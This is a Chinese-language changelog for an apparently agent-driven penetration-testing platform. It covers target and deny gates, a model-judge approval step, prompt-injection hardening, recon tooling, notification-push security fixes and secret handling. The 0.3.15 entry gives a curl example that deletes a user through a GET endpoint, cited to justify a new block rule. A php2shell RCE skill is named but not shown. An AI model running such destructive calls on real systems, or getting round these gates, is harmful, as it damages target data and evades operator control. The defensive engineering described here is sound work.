- **给模型的拒绝原因有上限**：阻断消息（deny 规则、评审或目标闸门）中的原因在到达模型前被截到 4000 字符并加截断标记；拦截日志存储的原因是原文不变（#192）。

### 目标闸门（S3b 第 1 阶段与 2.1）：默认关闭，仅 API

- **仅可选**：任务与会话上的 `target_gate` 默认为 `false`，通过 API（`POST`/`PATCH`）设置；没有界面。关闭时以下内容都不运行。决策 D2（默认开启闸门）**不**在 0.6.0 中（#178）。
- **钩子与范围**：规划器与主智能体以工具钩子运行，每个会话携带目标闸门范围（#177）。
- **schema、标志与批准请求**：`target_pins`，每个范围与 `host:port` 一个打开的请求，以及固定所显示地址的人工批准；pin 列表与撤销路由（#178）。
- **抽取、解析器、豁免、钩子中的决策**：声明的目标被抽取，应用阻断规则与豁免，解析名字，未被覆盖的目标等待人工批准（#179）。
- **渲染后的自定义工具目标**：自定义 `http` 或 `command` 工具渲染出的 URL 或命令都经过闸门（#180）。
- **继承**：受闸门约束的调用方派生的任务、以及由受闸门约束的任务触发的会话，都以受闸门状态启动；pin 绝不复制（#182）。
- **先看声明形式**：阻断与 URL 规则在任何 DNS 查询之前匹配声明的目标（#183）。
- **重定向跳**：WebFetch 与自定义 `http` 工具的每个重定向跳都被检查；未被覆盖的跳以 `TARGET_APPROVAL_PENDING` 失败（#185）。
- **固定拨号器**：在受闸门约束的范围中，WebFetch 与直接的自定义 `http` 调用在每一跳都只连接固定或豁免地址，不做直接重试（#186）。

### 其他变更

- **LLM 请求的自定义 User-Agent**：可选的按配置 `User-Agent`（裁剪首尾空白、无控制字符、最多 256 字节）；留空则用默认值。属于 #154，不含固定完整 URL 模式（#155）。
- **不可信输出边界开关**：`ARTEX_UNTRUSTED_BOUNDARY=1` 启用 Norma 对 worker、规划器、chat 与主智能体的工具结果框定；默认关闭（#166）。
- **意图认领租约与围栏（S3c）**：认领有 15 秒心跳、90 秒 TTL 与属主令牌，因此陈旧 worker 不再能覆盖结果；在飞意图在其认领过期时重新打开，而不是在启动时（#176）。

### 修复

- **自定义工具代理协议**：`use_recording_proxy` 此前产生 `http://http://...`；现在带协议的值按原样使用，裸 `host:port` 补上 `http://`（#187）。
- **`list_task_credentials` schema**：它此前输出 `"required": [""]`，严格提供方会拒绝，使每个 worker 失败；已修复，并在启动时对既有数据库做一次性修复。由 @kiserufetch 报告并首次修复（#130）。
- **MCP 协议版本**：Streamable HTTP 客户端协商版本（先提供 2025-11-25，再 2025-06-18），并在 `initialize` 之后发送协商到的版本（#132，修复 #131）。

### 构建、Docker 与测试

- **Docker 工具校验**：侦察工具按其发布校验和检查，sqlmap 固定到标签 1.9.9 的特定 commit，Node 22.23.4 来自 nodejs.org 并经 `SHASUMS256.txt` 校验，Playwright 包固定版本。承接 #127 的 Dockerfile 部分（#188）。
- **密钥不在构建上下文中**：`.dockerignore` 排除 `.env`、`config.json`、`jwt.key` 与 `backups`（#153）。
- **服务器测试在无 DSN 时跳过**：基于 Postgres 的 `./server` 测试在未配置数据库时跳过而不是失败（#175）。
- **Norma v0.4.4 到 v0.4.8**：v0.4.5（#160）、v0.4.6（#161）、v0.4.7（#184）、v0.4.8（#186）。

### 文档

- **README 中的 LLM base URL 说明**：Anthropic 的 base 没有 `/v1` 后缀；OpenAI 格式的 base 以 `/v1` 结尾（其后追加 `/chat/completions` 或 `/responses`）。#154 的后续（#157、#158）。

### 已知限制

- **目标闸门**：默认关闭且仅 API；默认开启（D2）不属于本版本。
- **对子进程是声明输入的检测而非执行**：闸门读取调用声明的目标；运行时才构建目标的子进程，或自定义脚本工具已存的代码，都看不到。只有 WebFetch 与直接的自定义 `http` 调用在连接时绑定；经代理的调用不绑定（录制代理绑定为步骤 2.2）。
- **URL 规则按书写的 URL 匹配**，不做规范化；请用域名、IP 或 CIDR 规则让智能体远离某主机（#183）。
- **事实来源**：`prove_goal` 信任模型在 `record_fact` 中声明的 `confidence`；F4 事实来源与来源检查在 0.7.0 到来。没有待处理证明的界面。
- **提示词规则对模型是建议性的**：尾部、目标锚点与技能规则都是提示词文本，其对模型行为的影响未测量。强制执行的部分是 `goal_met`/`prove_goal` 处理器、内置 deny 规则与目标闸门。
- **存储的工具描述**：新增的 `add_hint` 与 `prove_goal` 描述只到达全新数据库（#190）。
- **意图认领租约要求每个数据库一个版本**：旧二进制不发心跳，因此 0.6.0 实例会接管其活跃认领（#176）。
- **校验**：尚无路径产生 `blocked` 或 `false_positive`，非 HTTP 发现在 S1b 之前保持 `unverified`。
- **发现的推理字段未强制执行**：提示词与 `report_finding` 描述在置信度不高时要求 `counterevidence` 与 `confidence_rationale`，但发现没有置信度字段，因此没有东西强制它们；置信度字段及其执行是 0.7.0 的事项。提示词句子只到达全新数据库；schema 描述通过升级到达既有数据库（#193）。

## [0.5.1] - 2026-11-05

按客户端 IP 的登录限速并支持可信代理，新密码最少 12 个字符，二进制默认仅监听 loopback，JWT 签名密钥放在其专属 Docker 卷中。

### 变更

- **二进制默认监听 `127.0.0.1:8787`**：`-addr` 的默认值此前是 `:8787`，即所有接口。不带 `-addr` 运行 `artex` 或 `./start.sh` 现在只接受来自本机的连接；传 `-addr :8787` 以监听所有接口。Docker 不变：镜像在容器内以 `-addr :8787` 启动服务器，`docker-compose.yml` 已默认把它发布在 `127.0.0.1`（`ARTEX_BIND_ADDR`）。
- **新密码至少需要 12 个字符**（原为 8），在首次运行设置（`POST /api/auth/init` 与 `/setup` 页面）以及 `POST /api/auth/change-password` 中生效。登录不检查长度，因此按旧最低长度设置的密码在更改之前仍可用。`reset-password.sh` 执行同样的最低长度。

### 修复

- **JWT 签名密钥经容器重建后保留**：服务器此前把 `jwt.key` 写到可执行文件所在目录，即镜像中的 `/app`，因此密钥位于容器的可写层，重建容器（例如 `docker compose up -d --build`）会生成新密钥并把所有用户登出。密钥目录现在由 `ARTEX_JWT_KEY_DIR` 设置（默认：可执行文件所在目录，非 Docker 安装不变）。`docker-compose.yml` 把它设为 `/app/keys`，并把 `./keys` 绑定挂载到那里，位于文件管理器所浏览的 `./data` 之外。启动时若 `<密钥目录>/jwt.key` 缺失，则把 `data/jwt.key`、其次可执行文件目录中的密钥以 0600 复制到那里并删除旧文件；否则生成新密钥。既有密钥绝不被覆盖。升级 Docker 安装会把所有用户登出一次，因为旧密钥位于被替换的容器中；要保留会话，请在重建容器之前把它复制出来：

  ```bash
  mkdir -p keys
  docker cp artex-artex-1:/app/jwt.key ./keys/jwt.key
  ```

### 安全

- **登录限速**：`POST /api/auth/login` 允许每个客户端 IP 每分钟 10 次尝试。下一次尝试得到 429，带 `Retry-After` 头（秒）与 JSON 错误，该 IP 被封禁 1 分钟。被封禁期间的每次尝试以及之后的每次封禁都把等待时间翻倍，最多 15 分钟。成功登录会清除该 IP 的计数。没有按账号的锁定，因此登录失败无法从其他地址把管理员锁在外面。状态在内存中：重启即清除，空闲 15 分钟的 IP 被丢弃，最多跟踪 10,000 个 IP（最久未见的优先丢弃）。IP 是 TCP 对端地址，除非对端列在新的 `ARTEX_TRUSTED_PROXIES`（逗号分隔的 CIDR，默认空，由 `docker-compose.yml` 传入）中，否则忽略 `X-Forwarded-For`。对列出的对端，头从右向左读取，第一个不是可信代理的地址即客户端；客户端在更左侧添加的条目永不被使用。在反向代理之后请设置它：否则每个客户端都有代理的地址并共享一份预算，攻击者通过代理登录失败会把真实用户（包括管理员）封禁最多 15 分钟。README 的 nginx 示例现在发送 `X-Forwarded-For`。
- **`GET /api/health` 对匿名调用方隐藏版本**：没有有效令牌时只回答 `{"ok":true}`。带令牌时（Web 界面为其顶栏中的版本发送一个）回答不变：`ok`、`service` 与 `version`。

## [0.5.0] - 2026-11-04

Ollama 支持、首次运行认领的设置令牌、子进程密钥擦除、可从全新克隆构建的 Docker 镜像、Go 1.26.10 与 Node 22，以及 CI 中的竞态与 shellcheck 运行。标记为"direct commit"的条目未开拉取请求直接合入 `main`。

### 新增

- **Ollama 支持**：用于本地或局域网 Ollama 服务器的 `ollama` LLM 配置格式。设计上无需密钥：不需要 API 密钥，绝不继承 `OPENAI_API_KEY`，base URL 默认 `http://127.0.0.1:11434/v1` 并规范化为 `/v1` 根，该配置可在故障转移池、任务 LLM 链、模型列表与连接测试中使用。由 @glauberportella 贡献（#128）。
- **首次运行设置的设置令牌**：在未设置管理员密码期间，服务器在启动时生成随机的 128 位一次性令牌并打印到日志（`docker compose logs artex | grep "Setup token"`）。`/setup` 页面有对应字段，`POST /api/auth/init` 要求它（`setup_token`，恒定时间比较，缺失或错误时 403），密码存储后它被清除（#137）。
- **`ARTEX_BIND_ADDR`**：`docker-compose.yml` 发布 Web 界面的地址，默认 `127.0.0.1`（#137）。

### 安全

- **首次运行认领**：此前，在运维设置管理员密码之前到达全新安装 8787 端口的任何人都可以。现在初始化需要上述设置令牌，且 Docker 安装默认把 8787 发布在 `127.0.0.1`；远程访问请在 `.env` 中设置 `ARTEX_BIND_ADDR=0.0.0.0`，或使用反向代理或 SSH 隧道（#137）。
- **启动密钥从环境移除**：`ARTEX_PG_DSN`、`ANTHROPIC_API_KEY` 与 `OPENAI_API_KEY` 在 `server.New` 内被读取之后、在 MCP 发现 goroutine 与任务恢复循环启动之前被 unset，因此之后派生的智能体 shell、MCP stdio 服务器与自定义工具不再继承它们（#136）。二进制传递了启用此行为的选项，但 `New` 未应用其选项，因此 #136 的擦除从未运行，直到 #146 修复（#146）。它不覆盖的内容见已知问题。
- **已保存的 API 密钥只发往其自身端点**：`POST /api/llm/test` 与 `POST /api/llm/models` 此前把已保存的密钥（配置的或全局的）用于请求体中的任何 `base_url`，因此精心构造的请求可把它发到另一主机。现在只有请求的提供方与规范化 base URL 与保存时一致时才发送已保存密钥；否则请求必须携带 `api_key`（#142）。
- **`ARTEX_LLM_PROVIDER` 不区分大小写匹配**：`Ollama` 或带前后空格的值此前落入 Anthropic 默认，并把 `ANTHROPIC_API_KEY` 发往配置的 base URL（#140）。

### 修复

- **环境路径上的 Ollama base URL**：`ARTEX_LLM_BASE_URL=http://host:11434` 与已保存配置路径一样被规范化为 `/v1` 根，因此通过环境配置的局域网 Ollama 服务器不再在 chat 上回答 404（direct commit 1c35c9c）。
- **格式错误的 `config.json` 是错误**：`config.Load` 此前忽略解析错误并视文件为缺失，表现为误导性的"no database config found"或被静默忽略的 `skill_dir`。现在读取或解析错误连同文件路径返回，启动退出（#141）。
- **`install.sh` 转义其写入内容**：本地安装通过 JSON 转义器写入 `config.json` 字符串值并要求数字端口；Docker 安装在 `.env` 替换之前转义 Postgres 密码与 API 密钥中的 `\`、`|` 与 `&`（#141）。
- **`scripts/backup.sh --keep 0` 被拒绝**：它此前会删除每个转储（包括刚写入的那个）并仍报告成功。带前导零的值也被拒绝（#139）。
- **`backups/` 再次被忽略**：缺失的换行把它并入了上一行 `.gitignore`，因此数据库转储显示为未跟踪文件（#138）。

### 构建与 CI

- **镜像从源码构建而非拉取**：`docker-compose.yml` 不再引用 `autumn27/artex` 命名空间，其仓库已不存在，且其持有者可随时重新发布该名字。`install.sh` 与 `update.sh` 本地构建镜像（direct commit 1ed154e）。
- **全新克隆可构建镜像**：Dockerfile 此前复制预构建的 `dist/<arch>/artex`，干净检出中没有它。现在是多阶段构建：Node 22 阶段运行前端静态导出，Go 1.26 阶段以发布二进制作业的标志（无 CGO 交叉编译、`-trimpath`、版本戳）运行 `build.sh`，运行阶段复制结果（#147）。
- **`update.sh` 拒绝重建陈旧代码**：当 `git pull --ff-only` 在分叉的克隆上失败（包括 2026-10-23 历史重写之前的每个克隆），现在它以恢复命令停止，而不是警告后重建旧树并打印"Build complete"（direct commit 1ed154e）。
- **CI 运行竞态检测器与 shellcheck**：对除 `./server` 外每个有测试的包运行 `go test -race -p 1`，并对 `install.sh`、`update.sh`、`start.sh` 与 `scripts/backup.sh` 运行 `shellcheck -S warning`（#144）。竞态运行使用自己的数据库（direct commit 0477751）。

### 升级说明

- **Go 1.26.10** 在 `go.mod` 中（原 1.26.3），以及 **`golang.org/x/net` v0.62.0**（原 v0.58.0），后者把 x/crypto 提到 0.58.0、x/text 到 0.43.0、x/sys 到 0.49.0、x/sync 到 0.24.0、x/mod 到 0.41.0、x/tools 到 0.51.0（#145）。
- **运行时镜像中的 Node 22**：用 NodeSource `setup_22.x` 而非已停止支持的 `setup_20.x`，与 CI 和发布工作流一致（#143）。

### 已知问题

- **密钥擦除有局限**：`os.Unsetenv` 只改变 Go 运行时的副本，因此以同一用户运行的进程仍可读取服务器的 `/proc/<pid>/environ`（在 Docker 中还有 PID 1，即 `start.sh`）。可能携带凭据的其他变量（如 `ARTEX_LLM_PROXY`）不被擦除。
- **LLM 测试与模型列表端点仍从请求取 `proxy`**，因此当 base URL 为明文 HTTP 时，已保存密钥可经请求提供的代理传输。
- **含 URL 特殊字符的 Postgres 密码**（`@`、`/`、`#`、`?`）会破坏 `docker-compose.yml` 通过插值构建的 `ARTEX_PG_DSN`，且 Compose 会插值 `.env` 中的 `$`。
- **构建上下文包含本地密钥**：`.dockerignore` 不排除 `.env`、`config.json` 或 `jwt.key`，因此构建阶段的 `COPY . .` 把它们放进本地构建器缓存的构建阶段层。它们不会被复制进最终镜像。
- **镜像供应链**：侦察工具以固定版本下载但未做校验和验证，sqlmap 跟踪其默认分支，Playwright 包以 `@latest` 安装。草案 #127 提出校验和验证。
- **本版本未发布 Docker 镜像**：发布工作流的 `docker` 作业只在设置 `DOCKERHUB_ENABLED` 时运行，且它仍下载 Dockerfile 已不再使用的预构建二进制到 `dist/`。请用 `docker compose up -d --build` 从源码构建镜像。
- **CI 缺口**：没有 `docker build` 作业。四个测试自行跳过（全新数据库或时序失败，见 #9）。
- **本版本已报告但未修复**：`list_task_credentials` 输出无效的 `"required": [""]` schema，严格 LLM 提供方会拒绝（#130），以及 MCP Streamable HTTP 客户端对只支持协议版本 2025-11-25 的服务器失败（#131；修复在 #132 提出）。

## [0.4.0] - 2026-10-23

本 fork 的首个发布。底层引擎仍是上游的，但本分支在其上承载了一长段运维工作：侦察工具箱与技能、发现纪律、成本核算与容器打包。

### 新增

- **镜像中的侦察工具箱**：nuclei、httpx、subfinder、katana、ffuf 与 dalfox 以发布固定版本安装，另有跟踪默认分支的 sqlmap 检出，各自在构建时做冒烟测试（运行一次，未做校验和验证），因此猎取 worker 可直接调用它们（#112）。校验和验证随 #127 到来。
- **递归侦察技能**（`bbot-recon`）：bbot v3.0.2 装在其独立 virtualenv 中并预装模块依赖。策略约束的模式（禁止扫描器时纯被动种子、主动安全、仅在明确许可时高噪）以及 JSONL 摄入到事实图（#118）。
- **php2shell 技能**：通过 session.upload_progress 链把文件包含发现转为已验证的 RCE，先在实验环境并受项目策略约束（#113）。
- **代码审计与逆向工程技能**（#55、#77）。
- **目标歧义闸门**：任务创建拒绝未点名任何目标的目标以及少于 80 字符的目标；`[targetless]` 让确实没有目标的任务退出该检查（#111）。
- **LLM 链加固**：有序配置链上的连续失败升级，以及按意图的配置轮转（严格轮询，`llm_rotate`）（#111、#114）。
- **停滞警告**：图概览在 worker 重复同一方向而未产生发现时告知它（#111）。
- **按任务的凭据保险柜**：账号按任务存储，允许智能体生成的密码，注入 worker 上下文并从任务页管理。
- **成本台账**：按调用计量 token 支出，用量在界面中呈现，评审/兜底调用单独计数（#71、#74）。
- **备份脚本与 MCP 健康报告**（#43、#44）。
- **带环境交接的 ask-operator 工具**（#45、#57）。
- **DrostBench 语料与基准测试框架**（#59、#95、#96、#97、#98）。
- **每个测试包一个数据库**，消除跨包测试竞态（#82）。

### 变更

- **Norma 升级到 v0.4.4**：按任务的进程树内存看门狗、UTF-8 对齐的输出截断、非交互子进程环境、message_delta 用量恢复以及流式修复（#121）。
- **规划器静默模式**，减少长运行中的叙述（#81、#88）。
- **发现纪律**：证明依据闸门、实测影响、对抗性验证与去重规则决定发现在上报之前必须包含什么（#51、#53、#63、#69）。
- **种子材料与 MCP 工具描述的提示词注入加固**（#49）。
- **暂停保留任务超时预算**，暂停时间在任务时钟中冻结（#2、#110）。
- **执行器种子中的截止时间契约**（#65）。
- **任务详情指标与结果卡片**总结已完成的运行（#92、#102）。
- **规划器的技能缺口与循环契约报告**（#104、#106）；RSI 笔记在 #108 作为文档落地。

### 移除

- **应用内自更新与自动版本检查**：更新源硬编码到已不存在的仓库，其校验和来自同一发布。`selfupdate` 包、`/api/update/*` 端点、顶栏更新徽章与"版本与更新"设置卡片已移除；`start.sh` / `start.bat` 现在只在崩溃后重启进程。请用 `update.sh` 或发布归档升级。（#125，由 @stevenAthompson 贡献）

## [0.3.15] - 2026-10-07

### 拦截

#### 新增

- **新增针对删除类端点路径的内置拦截规则**：此前内置的 HTTP 破坏性规则只匹配 DELETE **方法**，而多数应用通过 GET/POST 触发删除，因此像 `curl 'http://t/api/user/delete?id=1'` 这样的调用会真的删除目标数据。现在新的 `deny` 规则覆盖 `/delete /del /remove /unlink /erase /destroy`（动词之后必须是分隔符，因此 `/delivery`、`/details`、`/delta` 不会被误拦）。既有实例升级后也能获得；可在"系统 → 命令拦截"中禁用或删除。
- **模型兜底批准的 token 用量可单独查看**：批准调用此前没有独立计量，用量只能猜测。现在它被单独计量——在"系统 → 命令拦截"的"模型兜底批准"开关下有新的用量卡片，含五项累计统计——调用次数、输入、输出以及缓存读/写——外加最近 30 天每日消耗的迷你柱状图。

### 漏洞推送

#### 新增

- **漏洞发现可推送到 IM**：新的"系统 → 通知推送"页面可把扫描发现推送到六个渠道：**钉钉、飞书、企业微信、通用 Webhook、Telegram 与邮件**。每种类型任意数量实例，各自有启用/停用、限速与过滤规则。
- **投递时机有实时与摘要两种模式**：实时模式在每次命中时立即发送；摘要模式按全局周期（默认 30 分钟）把它们合并为一条消息，顶部给出新的数量与严重度分布。要实现"高危实时、其余摘要"，创建两个渠道并分别配置。
- **过滤规则支持四个维度**：最低严重度、限制任务/资产范围、漏洞类型关键词包含与排除（排除优先），以及是否接收处置状态变更（默认关闭）。消息带"查看详情"按钮，其目标 URL 来自全局"回链地址"设置；留空则省略按钮。
- **投递历史与手动重发**：列出每次投递的状态、尝试次数、失败原因与渠道，可按渠道与状态过滤；失败项可一键重发（重发会重置重试计数）。
- **渠道凭据显示时被遮蔽**：Webhook URL、签名密钥、Bot Token、SMTP 密码等只以遮蔽值加尾部提示显示；原样提交遮蔽值表示"不修改"，清空输入则删除该字段。

#### 修复

> 本节是该功能初版发布后一轮安全审计的结果：每一项都先复现，再修复，再补回归测试。

- **修复了"改目标地址、保留凭据"导致遮蔽绕过（严重）**：配置合并此前对任何"未提及的键"保留已存值，因此只改地址而对凭据只字不提，就会让服务器把真实的已存凭据发往任意地址，且完全无提示。现在一旦目标地址变化，每个凭据字段都必须显式声明——提供新值，或显式留空表示不再需要。
- **修复了基于 markdown 的渠道对不可信内容零转义**：漏洞标题与摘要来自模型输出，资产 URL 来自扫描结果，因此精心构造的标题会在钉钉/企业微信/飞书中渲染为可点击的外部链接，图片语法会在渲染时被客户端抓取，泄露阅读者的 IP。现在一切单行化并转义 markdown 元字符，且转义发生在各渠道的渲染出口而不是共享的标题函数中。
- **修复了投递地址的 SSRF 面**：此前 loopback、内部与云元数据地址都可投递，失败响应正文的前 200 字节会进入 `last_error` 并在投递历史中回显，形成半盲读原语。现在防御在**拨号阶段**生效，覆盖 DNS 重绑定并拒绝跨主机重定向；loopback 与链路本地地址需要显式设置 `ARTEX_NOTIFY_ALLOW_LOCAL=1`，而 RFC1918 私有网络仍允许（自托管内部 SMTP 中继很常见）。
- **修复了推送凭据经错误消息泄露**：钉钉的 `access_token`、企业微信的 `key` 与 Telegram 的 bot token 都在 URL 中，投递失败时完整 URL 流入四处：`last_error`、投递历史、服务器日志与前端消息。现在统一脱敏，只保留 `scheme://host` 与底层原因。
- **修复了摘要消息被截断却把整批标记为已发送造成的静默丢失**：被截掉的漏洞既不在消息中也不在失败列表中，而投递历史显示成功。现在打包**按完整条目**进行——只有被打进本条消息的才被标记；其余回到队列在下一消息中继续且不消耗重试次数，消息头会说明还有多少条将跟进。
- **修复了最低严重度阈值笔误静默禁用过滤器**：当 `min_severity` 误写为 `hgih` 之类时，未知严重度的序数为 0，检查退化为恒真，以为自己只会收到高危发现的用户实际上收到了所有漏洞并灌进群里。现在写入路径校验该值并列出允许选项。
- **修复了 `rate_per_min = 0`（不限速）无法生效**：存储层此前把显式的 0 静默改写为默认值，因此以为已解除限速的运维仍被节流。现在该字段缺失时由 API 层填充默认值。
- **修复了摘要渠道完全绕过令牌桶**：`rate_per_min` 此前在摘要模式下毫无作用。现在认领的条目数同时受本轮预算与内存上限约束。
- **修复了失败处理按整批最大尝试次数判定、把新投递与旧的一起拖下水**：一条重试过两次的旧投递会把同批的全新投递也拉入失败，使新漏洞在未用一次重试前就永久丢失。现在按条目判定。
- **修复了摘要批次中快照无法解析的投递被静默标记成功**：这些条目在渲染阶段被跳过却随批次计为成功。现在显式标记失败并给出原因。
- **修复了单渠道每轮投递数可能超过租约时长**：在多实例部署中，租约过期的行会被重新认领、发送两次、尝试计数加两次。现在每轮上限由"租约 / 每次发送超时"派生，并有断言固定这些常量之间的关系。
- **修复了 Telegram 截断可能切断 HTML 实体**：截断此前避开半个标签但不避开 `&amp` 这类实碎片段，可能让解析器拒绝**整条**消息。现在两者都避开。
- **修复了邮件渠道把瞬时 SMTP 失败当作永久失败**：灰名单的 `450` 类 4xx 回复是应稍后重试的临时拒绝，此前全被判死——启用灰名单的服务器在首次尝试之后每次推送都会失败。现在按回复码首位区分：4xx 可重试，5xx 为永久。
- **修复了提交嵌套结构时遮蔽字面量实际被写入数据库**：`webhook.headers` 这类对象字段只能整体遮蔽或整体提交；把遮蔽哨兵塞进对象会被当作真实值存储，静默破坏认证。现在此类提交被显式拒绝。

#### 设计说明

- **漏洞写入事务是单条盲 INSERT**：`notification_events` 与漏洞在同一事务中写入，因此提交即保证两者原子一致。该 INSERT 刻意不读渠道表、不运行用户过滤规则，并包在 `SAVEPOINT` 中——否则一个配置错误的过滤条件就可能中止事务，把高危漏洞挡在数据库之外。
- **投递使用基于租约的认领而非长事务**：经 `FOR UPDATE SKIP LOCKED` 认领后，行被置为 `sending`，`next_attempt_at` 被推到未来作为租约，因此投递期间不持有数据库锁；崩溃进程遗留的行在租约过期后被重新认领——自愈且永不无限重试。
- **限速不消耗重试预算**：令牌桶先计算本轮配额，再认领这么多条目。反过来的顺序会给被限速器拦下的投递记一次尝试，三次尝试预算会纯粹因等待而烧光并落入失败。

### 测试基础设施

#### 修复

- **修复了公司 ICP 归属测试用例清理顺序导致的永久资产残留**：`defer d.Close()` 在函数返回时最先运行，`t.Cleanup` 在其后，因此所有清理语句都在已关闭的连接上运行且错误被丢弃——测试资产与公司永远留在数据库中，使其他断言资产数量的用例神秘失败。现在关闭连接也走 `t.Cleanup` 并最先注册，清理失败会被暴露。

### 流量

#### 新增

- **流量列表支持内容搜索、路径/状态码/长度过滤与列排序**：过滤行支持按**响应内容**（经全文索引）、**路径**、**状态码**（精确值或 `2xx` 之类分桶）与**响应长度区间**过滤；列头按时间、状态码与响应长度排序，排序偏好本地存储。新增两个索引，升级后自动生效；智能体工具的查询契约不变。
- **流量列表新增"清空全部"**：一次性删除所有流量记录（忽略当前过滤器），清理索引中不再记录的历史主机目录，然后运行完整压缩并报告实际释放的空间。已绑定漏洞的流量证据存于独立证据存储，不受影响。

#### 修复

- **修复了删除流量后磁盘空间不释放**：索引数据库创建时未启用 `auto_vacuum`，因此文件从不收缩；全文索引是 `contentless_delete`，`DELETE` 只写墓碑而不回收原 posting——删除流量实际上让索引更大（实测：6MB 捕获正文 → 16MB 索引，删除全部后仍为 16MB）。现在新建的索引数据库启用 `auto_vacuum=incremental`，每次删除后由后台分块运行执行全文索引合并与增量回收，逐步把空间还给系统（同一场景降到 104KB）；回收在块之间释放写锁，因此不阻塞流量录制。

> 升级提示：`auto_vacuum` 只能在创建数据库时设置，因此**既有实例的索引数据库仍是旧模式**，其上的增量回收是空操作（启动时打印一行提示）。对此类数据库，升级后墓碑增长停止，已占用空间可用"清空全部"回收一次——该步骤会把数据库转为增量回收模式，之后日常删除会自行生效。

### LLM

#### 修复

- **修复了自定义会话头在"一次性 LLM 调用"路径上不生效**：目标分解（第 0 轮）与冷节点压缩是一次性调用，没有会话记录存储，因此上下文上没有会话 id，网关读不到该头——对 opencode zen 这类头缺失即返回 400 的端点，表现为"第 0 轮失败，而后续规划器轮次完全正常"。现在两条路径都显式附带按探索稳定的会话 id，这也让 token 用量能正确归属到对应探索（此前完全未记录）。

### 工具

#### 修复

- **修复了 MCP 与自定义工具的输出截断不生效、大结果灌满上下文**：MCP 工具返回此前完全绕过截断，而 HTTP 式自定义工具因为拿到空的工具上下文，总是使用硬编码的 6000 字符而非会话配置的上限。现在两条路径都经 `actool.Capture`：截断到会话的 `MaxOutputChars`（默认 30000），并在配置了 `ToolOutputDir` 时把完整输出溢出到磁盘，消息中只保留开头摘录加文件指针。
- **norma 升级到 v0.4.3**：harness 层统一执行 `CaptureOnce`，因此任何工具（包括未来的）都不会再因漏掉截断而溢出上下文。

### 部署

#### 修复

- **修复了反向代理部署下活动流连接失败**：SSE 地址此前无条件拼为 `${hostname}:8787`；在反代到 443 的部署中，页面从 `https://domain/` 加载而 SSE 指向未公开暴露的 8787 端口，因此活动流不断重连。现在按 `NODE_ENV` 区分：生产默认同源，只有 `next dev` 保留 `:8787` 以绕过 Next.js 的 SSE 缓冲；`NEXT_PUBLIC_SSE_BASE` 覆盖仍然有效。README 增加了反向代理部署章节。

### 发现

#### 修复

- **修复了"按资产"视图的资产列表溢出后没有滚动条**：外层卡片只有 `max-height` 而没有确定高度，因此滚动视口的百分比高度无法解析——资产多时列表要么撑出卡片，要么被截断且无法滚动。现在高度上限直接落在资产树原生的滚动容器上，并随窗口高度自适应。

### 数据库

#### 修复

- **为连接池设上限**：`database/sql` 默认不限制应用自身可打开的连接数——池中没有空闲连接时它无条件新建，只有触及 PostgreSQL 的 `max_connections`（默认 100）才被拒绝。现在上限为 32；多余查询等待空闲连接，因此同一负载表现为变慢而非报错；若 `max_connections` 曾被调低，请相应调低此值。
- **改进连接复用**：`MaxIdleConns` 默认为 2，因此超过 2 个并发用户的连接一结束就被关闭，下一个请求必须重做 TCP 与 PostgreSQL 认证握手。现在空闲上限提升到与总上限一致，并加 30 分钟连接寿命与 5 分钟空闲淘汰，让池自然替换长期存活的坏连接。

### 贡献者

- [@Autumn-27](https://github.com/Autumn-27)

## [0.3.14] - 2026-09-24

### 任务列表

#### 新增

- **任务列表新增"漏洞"列**：按严重度（严重/高/中/低）分桶显示数量，非零桶按严重度着色，使每个任务的漏洞规模与分布一目了然。

#### 变更

- **"描述 / 目标"列变窄**：过长内容省略显示，悬停可见全文，减少长文本占用横向空间。

### 探索图与规划态势概览

#### 变更

- **精简规划态势概览（graph_overview）并为各列表设置数量上限**：最近事实、已完成意图、待处理意图、冷区摘要与已确认漏洞详情现在都是"最新窗口 + 数量兜底"，未显示的内容可按需查询；这显著减少每轮 LLM 上下文大小，避免长任务中的上下文膨胀（关联任务概览的冷区也受限流）。

#### 修复

- **折叠冷节点后，消除了探索图中摘要节点与发现节点之间的反向重复边**。

### 贡献者

- [@Autumn-27](https://github.com/Autumn-27)

## [0.3.13] - 2026-09-19

### 资产拦截

#### 新增

- **新增全局资产拦截规则（黑名单）**：支持录入精确匹配与模糊匹配的域名 / IP / URL 以及 CIDR 网段，规则支持完整增删改查与启用/停用；管理页位于"系统 → 资产拦截"；默认内置对政府（`.gov` / `.gov.cn`）与教育（`.edu` / `.edu.cn`）站点的模糊拦截。
- **资产拦截接入执行链**：在派发意图（`add_intent`）或插入资产（`insert_assets`）之前，智能体先对目标资产做拦截检查——命中拦截的意图不派发，命中拦截的资产不插入，智能体收到资产信息与拦截原因。
- **新增任务级拦截 / 允许（白名单）规则**：独立于全局规则，仅对本任务生效。判定顺序为"先拦截、后允许"——命中拦截即禁止；未命中拦截但任务配置了允许规则且无一条匹配时"不允许测试"；未配置允许规则时白名单不启用。规则可在创建任务时录入，并在任务详情"概览"中增删改与启用/停用。
- **任务模板支持预设分类与任务级拦截/允许规则**：模板可保存任务分类与一组任务级规则，应用模板会把它们带入新任务表单。

### 操作评审

#### 修复

- **收紧模型评审的输出协议以减少截断导致的误放行**：判定注释上限从 500 汉字降到 120，并强制"只输出 JSON，不加前言或代码块"，避免被 `MaxTokens` 截断的判定无法解析随后按模型失败策略放行（fail-open）。

### 任务归档

#### 修复

- **归档跳过符号链接而不是让整个包失败**：归档格式端到端只支持普通文件与目录，此前工作目录中任何符号链接都会使整个任务归档失败；现在该链接被跳过并记一条日志，其余文件正常归档（不跟随链接，也不会逃出目录树）。

### 账号与合规

#### 新增

- **登录前新增"使用条款与免责声明"对话框**：登录需要勾选同意框。

### 许可证与依赖

#### 变更

- **项目现采用 AGPL-3.0 开源许可证**，README 的许可证与免责声明章节已改进。
- **norma 升级到 v0.4.1**。

### 贡献者

- [@Autumn-27](https://github.com/Autumn-27)

## [0.3.12] - 2026-09-17

### 探索链广播板

#### 新增

- **任务详情页新增"探索链广播板"**（#144）：以时间线流呈现任务的探索节点（开始/目标/意图/事实/漏洞/提示/压缩），支持按类型过滤、关键词搜索、正序/倒序、分页与自动刷新；处于"第一页、最新在前"时它是一个每轮刷新的实时位置，离开它只累积未读数而不打扰阅读，并可一键"N 条新广播 · 回到最新"。按天分组，因此翻看长任务时也能看出"这是哪一天"。
- **广播板每行显示节点 id**（#145），便于与探索图交叉对照、定位具体节点。
